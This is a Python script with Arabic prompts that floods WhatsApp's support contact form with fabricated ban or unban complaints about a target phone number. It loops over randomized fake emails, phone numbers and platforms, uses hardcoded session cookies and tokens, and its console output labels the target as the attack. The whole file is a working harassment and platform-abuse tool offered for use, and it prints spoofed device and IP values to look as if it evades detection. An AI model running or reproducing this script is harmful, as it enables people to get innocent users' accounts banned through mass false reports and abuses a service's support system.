import requests
import time
import random
import json
import re
import string
from colorama import Fore, Style, init
init(autoreset=True)
import os
print(f"تم الإنشاء بواسطة 🅘🅜🅜🅤 🚩 2026/04/13 بواسطة الأسطورة طه")

def is_valid_country_code(phone_number):
    pattern = r"^\+\d{1,4}\d{10,12}$"  # تم التعديل للسماح بـ 10 إلى 12 رقماً
    return re.match(pattern, phone_number) is not None

while True:
    user_input = input(Fore.CYAN + "أدخل رقم الهاتف مع رمز الدولة (مثال: +92123456789): ")
    
    # التحقق باستخدام التعبير المنتظم
    if is_valid_country_code(user_input):
        replacement_number = user_input
        print(f"الرقم المدخل صالح: {replacement_number}")

        # خيار لاختيار حظر أو إلغاء حظر
        choice = input("هل تريد؟ (ban/unban): ").strip().lower()
        
        if choice == "ban":
            with open('message_ban_whatsapp.json', 'r', encoding='utf-8') as file:
                ban = json.load(file)
            print("تم تأكيد الرقم بنجاح.")
            break
        elif choice == "unban":
            with open('message_unban_whatsapp.json', 'r', encoding='utf-8') as file:
                ban = json.load(file)
            print("تم تأكيد الرقم بنجاح.")
            break
        else:
            print("خيار غير صالح، الرجاء اختيار 'ban' أو 'unban'.")
    else:
        print(f"{Fore.RED}الرجاء إدخال رقم صالح مع رمز الدولة، مثل: +20123456789")

def get_request_count():
    while True:
        try:
            num_requests = int(input(Fore.CYAN + "أدخل عدد الطلبات المراد إرسالها: "))
            if num_requests > 0:
                return num_requests
            else:
                print(Fore.RED + "الرجاء إدخال رقم أكبر من 0.")
        except ValueError:
            print(Fore.RED + "الرجاء إدخال رقم صالح.")

num_requests = get_request_count()        
# الرابط المستهدف
url = "https://www.whatsapp.com/contact/noclient/async/new/"

# رؤوس الطلب
headers = {
    "Host": "www.whatsapp.com",
    "Cookie": "wa_lang_pref=ar; wa_ul=f01bc326-4a06-4e08-82d9-00b74ae8e830; wa_csrf=HVi-YVV_BloLmh-WHL8Ufz",
    "Sec-Ch-Ua-Platform": '"Linux"',
    "Accept-Language": "en-US,en;q=0.9",
    "Sec-Ch-Ua": '"Chromium";v="131", "Not_A Brand";v="24"',
    "Sec-Ch-Ua-Mobile": "?0",
    "X-Asbd-Id": "129477",
    "X-Fb-Lsd": "AVpbkNjZYpw",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.86 Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept": "*/*",
    "Origin": "https://www.whatsapp.com",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "https://www.whatsapp.com/contact/noclient?",
    "Accept-Encoding": "gzip, deflate, br"
}

# قالب البيانات المرسلة في الطلب
data = {
    "country_selector": "",
    "email": "", 
    "email_confirm": "", 
    "phone_number": "", 
    "platform": "",
    "your_message": "",
    "step": "articles",
    "__user": "0",
    "__a": "",
    "__req": "",
    "__hs": "20110.BP%3Awhatsapp_www_pkg.2.0.0.0.0",
    "dpr": "1",
    "__ccg": "UNKNOWN",
    "__rev": "",
    "__s": "ugvlz3%3A6skj2s%3A4yux6k",
    "__hsi": "",
    "__dyn": "7xeUmwkHg7ebwKBAg5S1Dxu13wqovzEdEc8uxa1twYwJw4BwUx60Vo1upE4W0OE3nwaq0yE1VohwnU14E9k2C0iK0D82Ixe0EUjwdq1iwmE2ewnE2Lw5XwSyES0gq0Lo6-1Fw4mwr81UU7u1rwGwbu",
    "__csr": "",
    "lsd": "AVpbkNjZYpw",
    "jazoest": ""
}

def generate_random_email():
    length = 10  # طول الجزء العشوائي من الاسم
    random_name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))
    return f"{random_name}@gmail.com"

def generate_random_phone(country_selector):
    if country_selector == "EG": 
        return f"+20{random.choice([1, 2, 3])}{random.randint(100000000, 999999999)}"  
    elif country_selector == "US":
        return f"+1{random.randint(1000000000, 9999999999)}" 
    elif country_selector == "KR": 
        return f"+82{random.randint(100000000, 999999999)}" 
    elif country_selector == "CN": 
        return f"+86{random.randint(100000000, 999999999)}" 
    elif country_selector == "IN":
        return f"+91{random.randint(1000000000, 9999999999)}" 
    return "0123456789"

def save_response_to_log(response_text):
    with open("logs.txt", "a") as log_file:
        log_file.write(response_text + "\n")

def send_requests(num_requests, delay):
    with open("phones.db", "r") as file:
        phone = file.readlines()
    with open("ips.db", "r") as file:
        ip = file.readlines()

    countries = ["EG", "US", "KR", "CN", "IN"]  # قائمة الدول للاختيار منها
    for item in ban:
        item['message'] = item['message'].replace("[###]", replacement_number)

    for i in range(num_requests):
        try:
            # اختيار سطر عشوائي من القائمة
            random_name_phones = random.choice(phone).strip()
            random_ip = random.choice(ip).strip()
            random_item = random.choice(ban)
            # اختيار دولة عشوائية من القائمة
            country_selector = random.choice(countries)
            platforms = ["ANDROID", "IPHONE", "WHATS_APP_WEB_DESKTOP", "KAIOS", "OTHER"]
            jazoest = f"20000{random.randint(10000, 99999)}"
            __hsi = random.randint(1000000000000000000, 9999999999999999999)
            __req = round(random.uniform(0.1, 10), 6)
            __a = random.randint(1, 1000000000)
            __rev = random.randint(1000000000, 9999999999)
            data["country_selector"] = country_selector
            data["email"] = generate_random_email()
            data["email_confirm"] = data["email"]  # التأكد من أن email_confirm مطابق لـ email
            data["phone_number"] = generate_random_phone(country_selector)  # إنشاء رقم هاتف بناءً على الدولة
            data["your_message"] = random_item['subject'] + "%A0" + random_item['message']
            data["platform"] = random.choice(platforms)
            data["jazoest"] = jazoest
            data["__hsi"] = __hsi
            data["__req"] = __req
            data["__a"] = __a
            data["__rev"] = __rev
            response = requests.post(url, headers=headers, data=data)

            # التحقق مما إذا كان الطلب ناجحاً (رمز الحالة 200)
            if response.status_code == 200:
                print(f"{Fore.RED}طلب:{Fore.GREEN}({i+1}) {Fore.RED}الجهاز?:{Fore.GREEN}{random_name_phones} {Fore.RED}IP:{Fore.GREEN}{random_ip} {Fore.BLUE}-> {Fore.WHITE}البريد:{data['email']} | الهاتف:{country_selector} {data['phone_number']} | الهجوم -> {replacement_number}")
                save_response_to_log(response.text) 
            else:
                print(Fore.RED + f"{random_ip} {i+1} - فشل الطلب برمز الحالة: {response.status_code}")
            time.sleep(delay)
        except requests.exceptions.RequestException as e:
            print(f"{random_name_phones} {i+1} - حدث خطأ: {e}")

# إرسال 5 طلبات مع تأخير 10 ثوانٍ بين كل طلب
send_requests(num_requests, 10)